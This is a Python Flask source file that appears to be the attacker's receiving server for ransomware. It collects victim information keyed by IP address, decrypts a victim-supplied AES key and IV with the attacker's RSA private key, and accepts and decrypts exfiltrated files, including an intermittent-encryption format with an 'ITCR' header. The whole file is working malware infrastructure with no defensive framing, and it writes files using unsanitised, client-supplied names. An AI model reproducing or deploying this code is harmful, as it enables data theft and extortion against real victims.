from cryptography.hazmat.primitives.asymmetric import padding as rsa_padding
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding as aes_padding
from cryptography.hazmat.backends import default_backend
import os, json, struct

# Header starting bytes
MAGIC = b'ITCR'

# Modes definition
MODE_FULL = 0
MODE_INTERMITTENT = 1

# Directory associated to the victim
# Will be its IP address, separated by _
SAVE_DIR = ''

# RSA private key (to be loaded from filesystem)
RSA_PRIVATE_KEY = ''

# AES material (to be loaded from ransom)
AES_KEY = bytes()
AES_IV = bytes()

# Load the private RSA key from a file
def load_private_key(path="rsa_priv.pem"):
    with open(path, "rb") as key_file:
        return serialization.load_pem_private_key(
            key_file.read(),
            password=None,
        )


# Decrypt data using the private RSA key
def decrypt_from_rsa(encrypted_data, private_key):
    decrypted = private_key.decrypt(
        encrypted_data,
        rsa_padding.OAEP(
            mgf=rsa_padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(),
            label=None
        )
    )
    return decrypted


# Utility to decrypt AES encrypted data
def decrypt_cbc(cipher, ciphertext):
    decryptor = cipher.decryptor()
    padded_plaintext = decryptor.update(ciphertext) + decryptor.finalize()
    unpadder = aes_padding.PKCS7(128).unpadder()
    plaintext = unpadder.update(padded_plaintext) + unpadder.finalize()
    return plaintext


# Utility for intermittent decryption
def decrypt_intermittent(cipher, data):

    # Validate header start
    if data[:4] != b'ITCR':
        raise ValueError("Invalid file format")

    # Read mode - FULL = 0, INTERMITTENT = 1
    mode = data[4]

    # Full decryption
    if mode == MODE_FULL:
        return decrypt_cbc(cipher, data[5:])

    # Intermittent decryption
    elif mode == MODE_INTERMITTENT:

        # Parse header
        len_first, len_second, len_third = struct.unpack("<III", data[5:17])

        # Compute offsets
        offset = 17
        second_start = offset + len_first
        third_start = second_start + len_second
        fourth_start = third_start + len_third

        # Compute data blocks
        enc_first = data[offset:second_start]
        plain_second = data[second_start:third_start]
        enc_third = data[third_start:fourth_start]
        plain_fourth = data[fourth_start:]

        # Decrypt first and third
        decrypted_first = decrypt_cbc(cipher, enc_first)
        decrypted_third = decrypt_cbc(cipher, enc_third)

        return (
            decrypted_first +
            plain_second +
            decrypted_third +
            plain_fourth
        )



from flask import Flask, request, jsonify
app = Flask(__name__)


# Route to get victim info
@app.route('/info', methods=['POST'])
def receive_info():
    global SAVE_DIR
    try:
        # Get data
        data = request.get_json()

        # Get IP address
        client_ip = request.remote_addr or "unknown_ip"
        safe_ip = client_ip.replace(".", "_")

        # Make a directory to collect exfiltrated files
        script_dir = os.path.dirname(os.path.abspath(__file__))
        SAVE_DIR = os.path.join(script_dir, safe_ip)
        os.makedirs(SAVE_DIR, exist_ok=True)

        # Save data in a JSON file        
        file_path = os.path.join(SAVE_DIR, "info.json")
        
        with open(file_path, 'w') as f:
            json.dump(data, f, indent=4)

        return jsonify({"status": "success", "saved_to": file_path}), 200

    except Exception as e:
        return jsonify({"error": str(e)}), 500


# Route to get and decrypt AES key
@app.route('/key', methods=['POST'])
def receive_key():
    global AES_KEY
    encrypted_aes_key = request.data
    try:
        AES_KEY = decrypt_from_rsa(encrypted_aes_key, RSA_PRIVATE_KEY)
        return jsonify({'message': 'Key received successfully'})
    except Exception as e:
        return jsonify({'error': str(e)}), 500


# Route to get and decrypt AES IV
@app.route('/iv', methods=['POST'])
def receive_iv():
    global AES_IV
    encrypted_iv = request.data
    try:
        AES_IV = decrypt_from_rsa(encrypted_iv, RSA_PRIVATE_KEY)
        return jsonify({'message': 'Key received successfully'})
    except Exception as e:
        return jsonify({'error': str(e)}), 500


# Route to upload files and save them to filesystem
@app.route('/upload', methods=['POST'])
def upload_file():

    global SAVE_DIR

    # Initialize AES cipher
    cipher = Cipher(algorithms.AES(AES_KEY), modes.CBC(AES_IV), backend=default_backend())

    # Get data
    raw_file = request.data
    filename = request.headers.get('X-Filename')

    # Decrypt content using intermittent-aware function
    plaintext = decrypt_intermittent(cipher, raw_file)

    # Remove extension and save file
    with open(os.path.join(SAVE_DIR, filename), "wb") as out_file:
        out_file.write(plaintext)

    print(f"File saved: {filename}")
    return jsonify({'message': f'File {filename} received'})



if __name__ == '__main__':

    # Load private key before running the server
    RSA_PRIVATE_KEY = load_private_key()

    # Run
    app.run(host='0.0.0.0', debug=True)